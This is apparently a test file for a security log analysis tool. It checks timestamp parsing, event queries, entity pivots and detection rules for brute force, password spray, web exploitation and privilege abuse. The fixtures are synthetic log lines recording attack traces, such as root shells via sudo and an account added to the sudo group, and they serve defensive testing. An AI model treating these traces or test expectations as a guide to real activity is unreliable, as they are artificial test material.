import { scanSummary, startDesktop } from '../js/desktop.js';
// Run with: node --test tests/
import { readEvtx } from '../js/evtx.js';
import { evtxFile } from './evtx-file.mjs';
import { unpack, createImportBudget } from '../js/archive.js';
import { prepare, decodeFile, planImportedLogs, SYSTEMS, guessSystem, whyUnread } from '../js/collect.js';
import { recognize, recognizedWords } from '../js/recognize.js';
import { gzipSync, gunzipSync } from 'node:zlib';
import { execFileSync } from 'node:child_process';
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { parseLogs, parseTimestamp, ipContext, databaseAction, INPUT_BOUNDARY, joinLogInputs, countLogLines } from '../js/parse.js';
import { RULES, runRules, buildStorylines, reviewedStorylines, customRule, DEFAULTS, kmApart, storageDetails, storageReads, storageOpenings } from '../js/rules.js';
import { compile, splitMatches, orderEventRows, eventTableHostColumn, pageEvents, pageForLine, resolveLogLine, filterEvidenceEvents, selectEvents, eventFiltersActive, emptyEventFilters, EVENTS_PER_PAGE, filterBlindSpots, unreadMatchNavigation, filterFindings, findingFiltersActive, emptyFindingFilters, stepFinding, findingNavigation, entityTimeline, exactEntityQuery, recordedValueQuery, narrowEventQuery, eventTypePivot, findingActivityQuestions, entityTypeQuery, entityClockQuery, scopedEventEntity, entityRelatedGroups, relatedEntityQuery, pageRelatedEntities, relationshipEdges, entityStats, filterEntities, emptyEntityFilters, entityFiltersActive, pageEntities, adjacentLogLines, eventFieldFilter, eventFindingMarkers, allFindingEvidence, findingEvidenceSelection, resolveFindingEvidenceSelection, nearMissEvidenceSelection, resolveNearMissEvidenceSelection, findingContextRange, eventSourceFinding, nextEvidenceEvent, activityClocks, activityHistogram, activityBinRange, eventMatchNavigation, evidencePreview, clockGroup } from '../js/query.js';
import { makeRedactor, redactDeep, extractIndicators, pageIndicators, copyRawLine, createEvidenceRequestGate } from '../js/evidence.js';
import { answerParts, toMarkdown, exportFindingScope, isCaseExport, toJSON, findingEvidenceText, reviewEvidenceFile, numberedLogText, exportCaseName, redactInputLog } from '../js/report.js';
import { SCENARIOS } from '../js/samples.js';
import { says, attackSteps, stepTime, storyClock, storyFindingOrder } from '../js/narrative.js';
import { replayFrames, pickLines, holdFor } from '../js/replay.js';
import { prevention, preventionGroups, findingSafeguard } from '../js/prevent.js';
import { attackPath, attackPace, shortName } from '../js/path.js';
import { whoLoggedIn, loginRowQuery, ownerQuestion, ownerQuestionDetails } from '../js/logins.js';
import { lineParts } from '../js/lineparts.js';
import { toNavigator } from '../js/navigator.js';
import { layoutPicture } from '../js/picture.js';
import { startPractice, inOrder, isRight, LEVELS, KINDS, ofKind } from '../js/practice.js';

const one = line => parseLogs(line).events[0];
const analyze = text => { const p = parseLogs(text); const findings = runRules(p.events, DEFAULTS); return { ...p, findings, storylines: buildStorylines(findings, p.events, DEFAULTS) }; };
const ids = r => r.findings.map(f => f.rule.id);

test('timestamps carry an honest clock', () => {
  assert.equal(parseTimestamp('2026-11-30T08:00:00+02:00 x').time, Date.UTC(2026, 10, 30, 6));
  assert.equal(parseTimestamp('2026-11-30T08:00:00+02:00 x').clock, 'abs');
  assert.equal(parseTimestamp('2026-11-30 08:00:00 x').clock, 'local');
  assert.equal(parseTimestamp('Nov 30 08:15:03 web-01').clock, 'local');
  assert.equal(parseTimestamp('Nov 30 08:15:03 web-01', { syslogYear: 2026 }).clock, 'abs');
  assert.equal(parseTimestamp('Feb 30 08:15:03 x'), null, 'impossible dates are rejected');
  assert.equal(parseTimestamp('1764489600 x').time, 1764489600000);
});

test('return to a finding is limited to an exact evidence or unchanged context scope', () => {
  const evidence = [{ n: 1, time: { time: 1000, clock: 'abs' } }];
  const source = { id: 'finding-1', evidence }, other = { id: 'finding-2', evidence: [] };
  const range = { ...findingContextRange(evidence), findingId: source.id };
  assert.equal(eventSourceFinding([source, other], source.id, null), source);
  assert.equal(eventSourceFinding([source, other], null, range), source);
  assert.equal(eventSourceFinding([source, other], other.id, range), other);
  assert.equal(eventSourceFinding([source, other], Symbol('all evidence'), range), source);
  assert.equal(eventSourceFinding([source], Symbol('all evidence'), null), null);
  assert.equal(eventSourceFinding([source], null, findingContextRange(evidence)), null, 'no origin from a chart');
  assert.equal(eventSourceFinding([other], null, range), null, 'removed finding');
  assert.equal(eventSourceFinding([{ ...source, evidence: [{ n: 1, time: { time: 2000, clock: 'abs' } }] }], null, range), null, 'changed context');
  assert.equal(eventSourceFinding([source], null, null), null);
});

test('the next recorded event follows all evidence on a comparable clock', () => {
  const abs = (n, time) => ({ n, time: { time, clock: 'abs', label: 'ISO 8601' } });
  const local = (n, time, yearless = false) => ({ n, time: { time, clock: 'local', label: yearless ? 'syslog (no year/zone)' : 'ISO 8601 (no zone)' } });
  const evidence = [abs(1, 1000), abs(4, 3000)];
  const next = abs(8, 8000);
  const events = [abs(11, 9000), ...evidence, local(7, 4000), next, abs(9, 8000), abs(6, 3000)];
  assert.deepEqual(nextEvidenceEvent(evidence, events), { status: 'next', event: next, elapsed: 5000 });
  assert.deepEqual(nextEvidenceEvent(evidence, [local(7, 4000), ...evidence]), { status: 'none' });
  assert.deepEqual(nextEvidenceEvent([local(1, 1000, true)], [local(2, 2000), local(3, 5000, true)]),
    { status: 'next', event: local(3, 5000, true), elapsed: 4000 });
  assert.deepEqual(nextEvidenceEvent([local(1, 1000), local(2, 2000, true)], events), { status: 'mixed' });
  assert.deepEqual(nextEvidenceEvent([abs(1, 1000), local(2, 2000)], events), { status: 'mixed' });
  assert.deepEqual(nextEvidenceEvent([abs(1, 1000), { n: 2, time: null }], events), { status: 'untimed' });
  assert.deepEqual(nextEvidenceEvent([abs(1, Infinity)], events), { status: 'untimed' });
  assert.deepEqual(nextEvidenceEvent([], events), { status: 'untimed' });
});

test('finding context includes all evidence and five minutes of same-clock events around it', () => {
  const base = Date.UTC(2026, 11, 24, 8), pad = 300000;
  const event = (n, offset, clock = 'abs', label = '') => ({ n, raw: 'test', time: { time: base + offset, clock, label } });
  const evidence = [event(5, 3000), event(4, 0)]; // disordered input
  const range = findingContextRange(evidence);
  assert.deepEqual(range, { from: base - pad, to: base + 3000 + pad, group: 'abs' });
  const events = [event(1, -pad - 1), event(2, -pad), event(3, -1), ...evidence,
    event(6, 3001), event(7, 3000 + pad - 1), event(8, 3000 + pad), event(9, 0, 'local'), { n: 10, raw: 'test', time: null }];
  assert.deepEqual(selectEvents(events, '', range).rows.map(e => e.n), [2, 3, 5, 4, 6, 7]);
  assert.deepEqual(evidence.map(e => e.n), [5, 4], 'evidence is not changed');
  const yearless = event(1, 0, 'local', 'syslog (no year/zone)');
  const dated = event(2, 0, 'local', 'ISO 8601 (no zone)');
  assert.equal(findingContextRange([yearless]).group, 'yearless');
  assert.equal(findingContextRange([dated]).group, 'dated-local');
  assert.equal(findingContextRange([yearless, dated]), null);
  assert.equal(findingContextRange([evidence[0], dated]), null);
  assert.equal(findingContextRange([evidence[0], events.at(-1)]), null);
  assert.equal(findingContextRange([event(1, Infinity)]), null);
  assert.equal(findingContextRange([]), null);
});

test('activity chart keeps dated, yearless, UTC and unknown clocks separate', () => {
  const base = Date.UTC(2000, 11, 24, 8);
  const clock = (n, time, clock, label = '') => ({ n, raw: 'test', time: { time, clock, label } });
  const events = [
    clock(1, base, 'abs'), clock(2, base, 'local', 'ISO 8601 (no zone)'),
    clock(3, base, 'local', 'syslog (no year/zone)'),
    clock(4, base + 999, 'local', 'ISO 8601 (no zone)'),
    clock(5, base + 1000, 'local', 'ISO 8601 (no zone)'),
    clock(6, base + 1000, 'abs'), clock(7, base, 'unknown'),
    clock(8, Infinity, 'abs'), { n: 9, raw: 'test', time: null }
  ];
  const { groups, untimed } = activityClocks(events);
  assert.deepEqual(groups.map(g => [g.id, g.events.map(e => e.n)]), [
    ['abs', [1, 6]], ['dated-local', [2, 4, 5]], ['yearless', [3]]
  ]);
  assert.equal(untimed, 3);
  assert.deepEqual(activityClocks([]), { groups: [], untimed: 0 });
  for (const group of groups) {
    const chart = activityHistogram(group);
    const all = chart.bins.flat();
    assert.deepEqual(all, group.events);
    for (let i = 0; i < chart.bins.length; i++) {
      const range = activityBinRange(chart, i);
      assert.deepEqual(selectEvents(events, '', range).rows, chart.bins[i], 'filter matches exactly the visible bar');
    }
  }
  const chart = activityHistogram(groups[1]);
  assert.equal(chart.step, 1000);
  assert.deepEqual(chart.bins.map(rows => rows.map(e => e.n)), [[2, 4], [5]]);
  assert.equal(activityBinRange(chart, 2), null);
});

test('untimed activity filter keeps recognized events separate from timed events and unread lines', () => {
  const base = Date.UTC(2026, 11, 24, 8);
  const events = [
    { n: 1, raw: 'alpha', time: { time: base, clock: 'abs' } },
    { n: 2, raw: 'alpha', time: null },
    { n: 4, raw: 'alpha', time: { time: base, clock: 'local', label: 'syslog (no year/zone)' } },
    { n: 5, raw: 'beta', time: { time: Infinity, clock: 'abs' } },
    { n: 6, raw: 'alpha', time: { time: base, clock: 'unknown' } },
    { n: 8, raw: 'beta', time: { time: base, clock: 'local' } },
    { n: 9, raw: 'alpha' }
  ];
  const range = { group: 'untimed' };
  const selected = selectEvents(events, '', range);
  assert.deepEqual(selected.rows.map(e => e.n), [2, 5, 6, 9]);
  assert.equal(selected.rows.length, activityClocks(events).untimed);
  assert.deepEqual(selectEvents(events, 'alpha', range).rows.map(e => e.n), [2, 6, 9]);
  const finding = { evidence: [events[0], events[1], events[3]] };
  const filtered = selectEvents(events, 'alpha', range, finding);
  assert.deepEqual(filtered.timeScoped.map(e => e.n), [2, 5], 'quick-filter counts use the time and evidence scope');
  assert.deepEqual(filtered.rows.map(e => e.n), [2]);
  assert.equal(numberedLogText(selected.rows), 'L2\talpha\nL5\tbeta\nL6\talpha\nL9\talpha\n');
  assert.equal(selectEvents(events, '', null).rows.length, events.length);
  assert.equal(selectEvents([], '', range).rows.length, 0);
  const untimed = events.filter(e => selected.rows.includes(e));
  assert.deepEqual(activityClocks(untimed), { groups: [], untimed: untimed.length });
});

test('coverage queries match exactly the chart clock groups and parser', () => {
  const time = Date.UTC(2026, 11, 24);
  const events = [
    { n: 1, raw: 'one', parser: 'json', time: { clock: 'abs', time, label: 'ISO 8601' } },
    { n: 2, raw: 'two', parser: 'sshd', time: { clock: 'local', time, label: 'ISO 8601 (no zone)' } },
    { n: 3, raw: 'three', parser: 'sshd', time: { clock: 'local', time, label: 'syslog (no year/zone)' } },
    { n: 4, raw: 'four', parser: 'json', time: null },
    { n: 5, raw: 'five', parser: 'sudo', time: { clock: 'unknown', time } },
    { n: 6, raw: 'six', parser: 'json', time: { clock: 'abs', time: Infinity } },
  ];
  const { groups, untimed } = activityClocks(events);
  for (const group of groups) {
    assert.deepEqual(events.filter(compile(exactEntityQuery('clock', group.id))), group.events);
  }
  assert.deepEqual(events.filter(compile('clock:=untimed')).map(e => e.n), [4, 5, 6]);
  assert.equal(events.filter(compile('clock:=untimed')).length, untimed);
  assert.deepEqual(events.filter(compile('parser:=json clock:=untimed')).map(e => e.n), [4, 6]);
  assert.deepEqual(events.filter(compile(exactEntityQuery('parser', 'sshd'))).map(e => e.n), [2, 3]);
});

test('activity chart bins never overlap, even with widely spaced fractional steps', () => {
  const events = [0, 10000, 100000, 100001].map((time, i) => ({ n: i + 1, raw: 'test', time: { time, clock: 'abs' } }));
  const chart = activityHistogram(activityClocks(events).groups[0]);
  assert.equal(chart.bins.length, 48);
  assert.equal(chart.bins.flat().length, 4);
  chart.bins.forEach((rows, i) => {
    const range = activityBinRange(chart, i);
    if (!rows.length) assert.equal(range, null);
    else assert.deepEqual(selectEvents(events, '', range).rows, rows);
  });
});

test('web access log converts the zone offset to UTC', () => {
  const e = one('203.0.113.9 - - [30/Nov/2026:10:00:00 +0200] "GET /a?b=1 HTTP/1.1" 404 12 "-" "curl/8"');
  assert.equal(e.time.time, Date.UTC(2026, 10, 30, 8));
  assert.deepEqual([e.src, e.fields.status, e.fields.path, e.fields.agent, e.outcome], ['203.0.113.9', 404, '/a?b=1', 'curl/8', 'failure']);
});

test('sshd, sudo, account, firewall and Windows parsers extract fields', () => {
  let e = one('2026-11-30T08:00:00Z h sshd[1]: Failed password for invalid user oracle from 203.0.113.4 port 22 ssh2');
  assert.deepEqual([e.type, e.user, e.src, e.fields.invalidUser, e.host], ['Failed login', 'oracle', '203.0.113.4', true, 'h']);
  e = one('Nov 30 08:22:41 web-01 sudo: deploy : TTY=pts/0 ; PWD=/home ; USER=root ; COMMAND=/bin/bash');
  assert.deepEqual([e.type, e.user, e.fields.runAs, e.fields.command], ['Privileged command', 'deploy', 'root', '/bin/bash']);
  e = one('Nov 30 08:22:41 h sudo: eve : 3 incorrect password attempts ; TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/sh');
  assert.equal(e.type, 'Privilege denied');
  e = one("Nov 30 08:22:41 h usermod[2]: add 'sysupdate' to group 'sudo'");
  assert.deepEqual([e.type, e.user, e.fields.group], ['Added to privileged group', 'sysupdate', 'sudo']);
  e = one('Nov 30 08:22:41 fw kernel: [UFW BLOCK] SRC=203.0.113.4 DST=10.0.0.1 PROTO=TCP DPT=3389');
  assert.deepEqual([e.type, e.src, e.fields.dport], ['Firewall deny', '203.0.113.4', 3389]);
  e = one('2026-12-02T13:00:00Z DC01 EventID=4625 TargetUserName=j.smith IpAddress=198.51.100.31');
  assert.deepEqual([e.type, e.user, e.src, e.host], ['Failed login', 'j.smith', '198.51.100.31', 'DC01']);
});

test('impossible or truncated ISO timestamps never become a different valid date or clock', () => {
  for (const time of [
    '2026-02-29T09:00:00Z', '1900-02-29T09:00:00Z', '2026-02-30T09:00:00+0200',
    '2026-04-31 09:00:00', '2026-01-00T09:00:00Z', '2026-00-22T09:00:00Z',
    '2026-12-22T24:00:00Z', '2026-12-22T09:60:00Z', '2026-12-22T09:00:60Z',
    '2026-12-22T09:00:00+99', '2026-12-22T09:00:00+05:0', '2026-12-22T09:00:00+0599',
    '2026-12-22T09:00:00-2400', '2026-12-22T09:00:00-', '2026-12-22T09:00:00.',
    '2026-12-22T09:00:00Zx', '2026-12-22T09:00:00,123', '2026-12-22T09:00:000Z'
  ]) {
    assert.equal(parseTimestamp(time), null, time);
    assert.equal(parseTimestamp(time + ' host'), null, time);
  }
  const valid = [
    ['2000-02-29T08:00:00Z', Date.UTC(2000,1,29,8), 'abs'],
    ['2024-02-29T23:30:00.123456-0230', Date.UTC(2024,2,1,2,0,0,123), 'abs'],
    ['2026-12-22T00:00:00+05:30', Date.UTC(2026,11,21,18,30), 'abs'],
    ['2026-12-22 09:00:00.1', Date.UTC(2026,11,22,9,0,0,100), 'local']
  ];
  for (const [timestamp,time,clock] of valid) {
    const got = parseTimestamp(timestamp+' host');
    assert.deepEqual([got.time,got.clock,got.len], [time,clock,timestamp.length]);
  }
});
test('an invalid date retains raw log proof without inventing a guessed-login timeline', () => {
  const row = (time,outcome) => J({'@timestamp':time, event:{action:'login',outcome}, user:{name:'synthetic'}, source:{ip:'203.0.113.10'}});
  const fails = Array.from({length:6},(_,i)=>row('2026-02-30T09:00:0'+i+'Z','failure')), win = row('2026-03-02T09:00:10Z','success');
  const input = [...fails,win].join('\n'), c = analyze(input);
  assert.equal(c.events.length,7); assert.ok(c.events.slice(0,6).every(e=>e.type==='Failed login' && e.time===null));
  assert.deepEqual(c.events.map(e=>e.raw),[...fails,win]); assert.ok(!ids(c).includes('success-after-fail')); assert.ok(!ids(c).includes('brute-force'));
  const csv = toCSV({events:c.events,findings:c.findings,verdicts:{}}).trim().split('\r\n').slice(1).map(line=>line.split(',').slice(0,4));
  assert.deepEqual(csv[0],['7','2026-03-02T09:00:10.000Z','utc','']); assert.ok(csv.slice(1).every(r=>r[1]===''&&r[2]==='unknown'));
  const genuine = analyze(input.replaceAll('2026-02-30','2026-03-02'));
  const hit = genuine.findings.find(f=>f.rule.id==='success-after-fail'); assert.deepEqual(hit.evidence.map(e=>e.n),[1,2,3,4,5,6,7]); assert.ok(ids(genuine).includes('brute-force'));
});
test('common access and W3C timestamps do not normalize bad wall dates', () => {
  const web = ts => `192.0.2.5 - - [${ts}] "GET / HTTP/1.1" 200 10`;
  for (const ts of ['30/Feb/2026:09:00:00 +0000','22/Dec/2026:24:00:00 +0000','22/Dec/2026:09:00:00 +0599','22/Dec/2026:09:00:00 -2400']) {
    const e=one(web(ts)); assert.equal(e.type,'Web request'); assert.equal(e.time,null); assert.equal(e.raw,web(ts));
  }
  assert.equal(one(web('29/Feb/2024:23:30:00 -0230')).time.time,Date.UTC(2024,2,1,2));
  const header='#Fields: date time c-ip cs-method cs-uri-stem sc-status';
  const invalid='2026-02-30 09:00:00 192.0.2.5 GET / 200', valid='2024-02-29 09:00:00 192.0.2.5 GET / 200';
  const w3c=parseLogs([header,invalid,valid].join('\n'));
  assert.deepEqual(w3c.unparsed.map(l=>[l.n,l.raw]),[[2,invalid]]); assert.equal(w3c.events.length,1); assert.equal(w3c.events[0].time.time,Date.UTC(2024,1,29,9));
});

test('JSON lines map common field names', () => {
  const e = one('{"@timestamp":"2026-11-30T08:00:00Z","event":{"action":"user-login","outcome":"failure"},"source":{"ip":"203.0.113.7"},"user":{"name":"bob"}}');
  assert.deepEqual([e.type, e.src, e.user, e.time.clock], ['Failed login', '203.0.113.7', 'bob', 'abs']);
});

test('unparsed lines are reported, never dropped', () => {
  const p = parseLogs('hello world\n\nNov 30 08:15:03 web-01 sshd[1]: Accepted publickey for a from 192.0.2.1 port 1 ssh2');
  assert.equal(p.lines.length, 2); assert.equal(p.events.length, 1); assert.deepEqual(p.unparsed.map(l => l.n), [1]);
});

test('clocks are never mixed: yearless syslog does not correlate with ISO', () => {
  const text = ['Nov 30 08:15:00 h sshd[1]: Failed password for a from 203.0.113.1 port 1 ssh2', 'Nov 30 08:15:01 h sshd[1]: Failed password for a from 203.0.113.1 port 1 ssh2',
    '2000-11-30T08:15:02Z h sshd[1]: Failed password for a from 203.0.113.1 port 1 ssh2'].join('\n');
  assert.ok(!ids(analyze(text)).includes('brute-force'));
});

test('breach scenario: full storyline from recon to persistence', () => {
  const r = analyze(SCENARIOS.find(s => s.id === 'breach').text);
  for (const id of ['brute-force', 'spray', 'success-after-fail', 'web-scan', 'web-exploit', 'port-sweep', 'risky-sudo', 'account-change']) assert.ok(ids(r).includes(id), id);
  assert.equal(r.storylines[0].src, '203.0.113.42');
  for (const t of ['Reconnaissance', 'Credential Access', 'Initial Access', 'Privilege Escalation', 'Persistence']) assert.ok(r.storylines[0].stages.includes(t), t);
  assert.ok(!r.findings.some(f => f.rule.id === 'risky-sudo' && f.key === 'admin'), 'routine nginx restart is not risky');
});

test('windows scenario: coordinated attack is merged into one finding', () => {
  const r = analyze(SCENARIOS.find(s => s.id === 'windows').text);
  assert.equal(r.findings.filter(f => f.rule.id === 'distributed').length, 1);
  assert.ok(ids(r).includes('log-cleared'));
  assert.ok(r.storylines[0].stages.includes('Defense Evasion'));
});

test('internal sources get lower confidence and an explanation', () => {
  const r = analyze(SCENARIOS.find(s => s.id === 'benign').text);
  const f = r.findings.find(f => f.rule.id === 'ssh-login-review');
  assert.equal(f.confidence, 'medium'); assert.match(f.context, /private/);
  assert.match(f.summary,/key login/); assert.ok(!ids(r).includes('success-after-fail'), 'a key login does not prove password guessing succeeded');
  assert.ok(!r.storylines.some(s => s.stages.includes('Persistence')), 'unrelated account creation is not chained');
});

test('query language', () => {
  const evs = parseLogs(SCENARIOS[0].text).events;
  assert.equal(evs.filter(compile('user:=deploy cat:priv')).length, 7);
  assert.ok(evs.filter(compile('status:>=400')).every(e => e.fields.status >= 400));
  assert.ok(evs.filter(compile('-cat:web')).every(e => e.category !== 'web'));
  assert.ok(evs.filter(compile('"zgrab"')).length > 5);
  assert.deepEqual(compile('bogus:1').unknownFields, ['bogus']);
});

test('entity timeline separates UTC, unzoned, yearless and untimed rows', () => {
  const evs = [
    { n: 1, time: { time: 1000, clock: 'abs', label: 'ISO 8601' } },
    { n: 2, time: null },
    { n: 3, time: { time: 500, clock: 'local', label: 'syslog (no year/zone)' } },
    { n: 4, time: { time: 5, clock: 'abs', label: 'ISO 8601' } },
    { n: 5, time: { time: 100, clock: 'local', label: 'ISO 8601 (no zone)' } },
    { n: 6, time: { time: 1, clock: 'local', label: 'syslog (no year/zone)' } },
  ];
  const groups = entityTimeline(evs);
  assert.deepEqual(groups.map(g => [g.label, g.rows.map(e => e.n)]), [
    ['UTC', [4, 1]], ['Local · no zone', [5]], ['Local · no year or zone', [6, 3]], ['No timestamp', [2]],
  ]);
  assert.deepEqual(groups.map(g => g.count), [2, 1, 2, 1]);
  const bounded = entityTimeline(evs, 4);
  assert.deepEqual(bounded.map(g => g.rows.map(e => e.n)), [[4], [5], [6], [2]]);
  assert.equal(bounded[0].last.n, 1);
  assert.equal(bounded[2].last.n, 3);
  assert.deepEqual(entityTimeline([]), []);
  assert.deepEqual(evs.map(e => e.n), [1,2,3,4,5,6], 'original order unchanged');
});

test('entity timeline can show the last rows within each separate clock', () => {
  const make = (n, time, clock, label) => ({ n, time: time === null ? null : { time, clock, label } });
  const evs = [
    make(1, 2000, 'abs', 'UTC'), make(2, 2000, 'abs', 'UTC'),
    make(3, 1000, 'abs', 'UTC'), make(4, 9000, 'local', 'no zone'),
    make(5, 8000, 'local', 'no zone'), make(6, 4000, 'local', 'no year/zone'),
    make(7, 5000, 'local', 'no year/zone'), make(8, null), make(9, null)
  ];
  const oldest = entityTimeline(evs, 4);
  const recent = entityTimeline(evs, 4, true);
  assert.deepEqual(oldest.map(g => g.rows.map(e => e.n)), [[3], [5], [6], [8]]);
  assert.deepEqual(recent.map(g => g.rows.map(e => e.n)), [[2], [4], [7], [9]]);
  assert.deepEqual(recent.map(g => g.label), oldest.map(g => g.label));
  assert.deepEqual(recent.map(g => g.count), oldest.map(g => g.count));
  assert.equal(recent[0].first.n, 3);
  assert.equal(recent[0].last.n, 2);
  assert.equal(recent[3].first, null);
  assert.equal(recent[3].last, null);
  assert.deepEqual(entityTimeline(evs, 200, true)[0].rows.map(e => e.n), [2, 1, 3]);
  assert.deepEqual(evs.map(e => e.n), [1,2,3,4,5,6,7,8,9], 'original order unchanged');
});

test('entity filters use an exact literal with protected special characters', () => {
  const value = 'Svc "Ops" ' + String.fromCharCode(92) + 'team';
  const evs = [value, value + '2', 'Svc Ops team'].map(user => ({ user, raw: user }));
  assert.deepEqual(evs.filter(compile(exactEntityQuery('user', value))), [evs[0]]);
  assert.deepEqual(compile('constructor:x toString:x').unknownFields, ['constructor', 'tostring']);
  assert.doesNotThrow(() => compile('constructor:x')(evs[0]));
  assert.equal(compile(exactEntityQuery('src', '2001:db8::1'))({src:'2001:db8::10', raw:''}), false);
});

test('activity-type pivots combine exact entity and type rather than unrelated matches', () => {
  const key = 'Svc "Ops" \u005cteam', type = 'Login "verified"';
  const events = [
    { user: key, type, raw: 'match' },
    { user: key + '2', type, raw: 'similar account' },
    { user: key, type: type + ' later', raw: 'similar type' },
    { user: 'other', type, raw: 'other account' },
  ];
  assert.deepEqual(events.filter(compile(entityTypeQuery('user', key, type))), [events[0]]);
  assert.equal(compile(entityTypeQuery('src', '2001:db8::1', type))({ src: '2001:db8::10', type, raw: '' }), false);
  assert.equal(compile(entityTypeQuery('host', 'web: east', type))({ host: 'web: east', type, raw: '' }), true);
});

test('finding questions open only exact recorded identities, including quotes and case', () => {
  const src = '2001:db8:AB::1', user = 'Svc "Ops" ' + String.fromCharCode(92) + 'team';
  const ev = (n, source, account, type, category, fields = {}) => ({ n, src: source, user: account, type, category, fields, raw: 'example' });
  const rows = [
    ev(1, src, user, 'Failed login', 'auth'),
    ev(2, src, user, 'Successful login', 'auth'),
    ev(3, src.toLowerCase(), user.toLowerCase(), 'Successful login', 'auth'),
    ev(4, src, user, 'Successful login later', 'auth'),
    ev(5, '192.0.2.8', user, 'Successful login', 'auth'),
    ev(6, '192.0.2.9', user.toLowerCase(), 'Successful login', 'auth'),
    ev(7, src, user, 'Privileged command', 'priv', { command: 'id' }),
    ev(8, src.toLowerCase(), user.toLowerCase(), 'Privileged command', 'priv', { command: 'whoami' }),
    ev(9, src, undefined, 'Successful login', 'auth'),
    ev(10, src, user, 'Other event', 'authority')
  ];
  const finding = { evidence: [rows[0]], rule: { entity: 'src', id: 'brute-force' } };
  const pivots = findingActivityQuestions(finding, rows);
  const lines = entry => rows.filter(compile(entry.query)).map(e => e.n);
  assert.deepEqual(lines(pivots[0]), [2,9]);
  assert.equal(pivots[0].a, `Yes: ${user}, account not recorded (first listed at L2)`);
  assert.deepEqual(lines(pivots[1]), [7,10]);
  assert.deepEqual(lines(pivots[2]), [2,5]);
  assert.equal(pivots[2].a, src + ', 192.0.2.8');
  assert.deepEqual(lines(pivots[3]), [7]);
  assert.equal(pivots[3].a, 'id');
  assert.equal(pivots.length, 5, 'a missing account does not create a meaningless pivot');
  assert.ok(pivots.every(p => p.n === lines(p).length));
  const userFinding = { evidence: [{...rows[0], src: undefined}], key: user, rule: {entity: 'user', id: 'test'} };
  const userPivots = findingActivityQuestions(userFinding, rows);
  assert.deepEqual(lines(userPivots[0]), [2,5]);
  assert.deepEqual(lines(userPivots[1]), [7]);
});

test('generated entity pivots preserve the exact recorded spelling and existing scope', () => {
  const log = [
    '2026-12-27T18:00:01Z East sshd[100]: Accepted publickey for Casey from 2001:db8:AB::1 port 50200 ssh2',
    '2026-12-27T18:00:02Z east sshd[101]: Accepted publickey for casey from 2001:db8:ab::1 port 50201 ssh2',
    '2026-12-27T18:00:03Z East sshd[102]: Failed password for Casey from 2001:db8:AB::1 port 50202 ssh2',
    '2026-12-27T18:00:04Z East sshd[103]: Accepted publickey for Casey2 from 2001:db8:AB::10 port 50203 ssh2',
  ].join('\n');
  const {events} = parseLogs(log), first = events[0];
  const match = q => events.filter(compile(q)).map(e => e.n);
  assert.deepEqual(events.map(e=>e.n),[1,2,3,4]);
  const grouped = entityStats(events, []);
  for (const field of ['user','host','src']) {
    const entity = grouped.find(e => e.kind===field && e.key===first[field]);
    assert.ok(entity);
    const expected=entity.events.filter(e=>e.type==='Successful login').map(e=>e.n);
    assert.deepEqual(match(recordedValueQuery(field,first[field])),entity.events.map(e=>e.n),field+' full pivot');
    assert.deepEqual(match(entityTypeQuery(field,first[field],'Successful login')),expected,field);
    assert.deepEqual(match(narrowEventQuery('type:="Successful login"', field+':'+first[field])),expected,field+' scoped');
  }
  // Manual case-insensitive exact searches still deliberately include both spellings.
  assert.deepEqual(match('user:="Casey"'),[1,2,3]);
  assert.deepEqual(match('user:=="Casey"'),[1,3]);
  assert.deepEqual(match(narrowEventQuery('user:="Casey"', 'user:Casey')),[1,3]);
  assert.deepEqual(match('host:="East"'),[1,2,3,4]);
  assert.equal(recordedValueQuery('dnsname','Example.COM'),exactEntityQuery('dnsname','Example.COM'));
  assert.equal(recordedValueQuery('status',403),exactEntityQuery('status',403));
});

test('exact entity event scopes can reopen only one observed source, account or host', () => {
  const events = [
    {n: 1, raw: 'first', src: '2001:db8:AB::1', user: 'Casey', host: 'East Lab', type: 'Successful login'},
    {n: 2, raw: 'second', src: '2001:db8:ab::1', user: 'casey', host: 'east lab', type: 'Successful login'},
    {n: 3, raw: 'third', src: '2001:db8:AB::1', user: 'Casey', host: 'East Lab', type: 'Failed login'},
  ];
  const origin = (q, range = null, evidence = null) => {
    const match = compile(q);
    return scopedEventEntity(events.filter(match), match.terms, range, evidence);
  };
  for (const kind of ['src', 'user', 'host']) {
    const key = events[0][kind];
    assert.deepEqual(origin(recordedValueQuery(kind, key)), {kind, key});
    assert.deepEqual(origin(entityTypeQuery(kind, key, 'Successful login')), {kind, key});
  }
  assert.equal(origin('user:="Casey"'), null);
  assert.equal(origin('user:case'), null);
  assert.equal(origin('-user:=="Casey"'), null);
  assert.equal(origin('user:=="Casey" host:=="East Lab"'), null);
  assert.equal(origin('user:=="Casey" type:="Missing"'), null);
  assert.equal(origin('user:=="Casey" first'), null);
  assert.equal(origin('user:=="Casey" type:="Successful login"', {from: 0, to: 100}), null);
  assert.equal(origin('user:=="Casey"', null, 'finding-1'), null);
});

test('host investigation ranks observed evidence once and keeps unrelated hosts separate', () => {
  const events = [
    { n: 1, host: 'web: east', src: '192.0.2.1', user: 'ops', raw: 'first' },
    { n: 2, host: 'web: east', src: '192.0.2.2', user: 'ops', raw: 'second' },
    { n: 3, host: 'web: east2', src: '192.0.2.1', raw: 'unrelated host' },
    { n: 4, host: '__proto__', raw: 'host only' },
    { n: 5, raw: 'unattributed' },
  ];
  const finding = { rule: { entity: 'host' }, key: events[0].host, score: 8.6, evidence: events.slice(0, 2) };
  const ranked = entityStats(events, [finding]);
  const hosts = ranked.filter(e => e.kind === 'host');
  assert.deepEqual(hosts.map(h => [h.key, h.risk, h.events.map(e => e.n), h.findings.size]), [
    ['web: east', 9, [1, 2], 1], ['web: east2', 0, [3], 0], ['__proto__', 0, [4], 0]
  ]);
  assert.deepEqual(events.filter(compile(exactEntityQuery('host', hosts[0].key))), hosts[0].events);
  assert.equal(ranked.find(e => e.kind === 'user' && e.key === 'ops').risk, 9);
  assert.equal(ranked.find(e => e.kind === 'src' && e.key === '192.0.2.1').events.length, 2);
});

test('entity risk excludes harmless reviews without removing supporting findings or events', () => {
  const events = [
    { n: 1, host: 'east', user: 'ops', src: '192.0.2.1' },
    { n: 2, host: 'east', user: 'ops', src: '192.0.2.1' },
    { n: 3, host: 'west', user: 'sam', src: '192.0.2.2' },
  ];
  const findings = [
    { id: 'a', rule: { entity: 'host' }, key: 'east', score: 9, evidence: events.slice(0, 2) },
    { id: 'b', rule: { entity: 'user' }, key: 'ops', score: 3, evidence: events.slice(0, 1) },
    { id: 'c', rule: { entity: 'src' }, key: '192.0.2.2', score: 5, evidence: events.slice(2) },
  ];
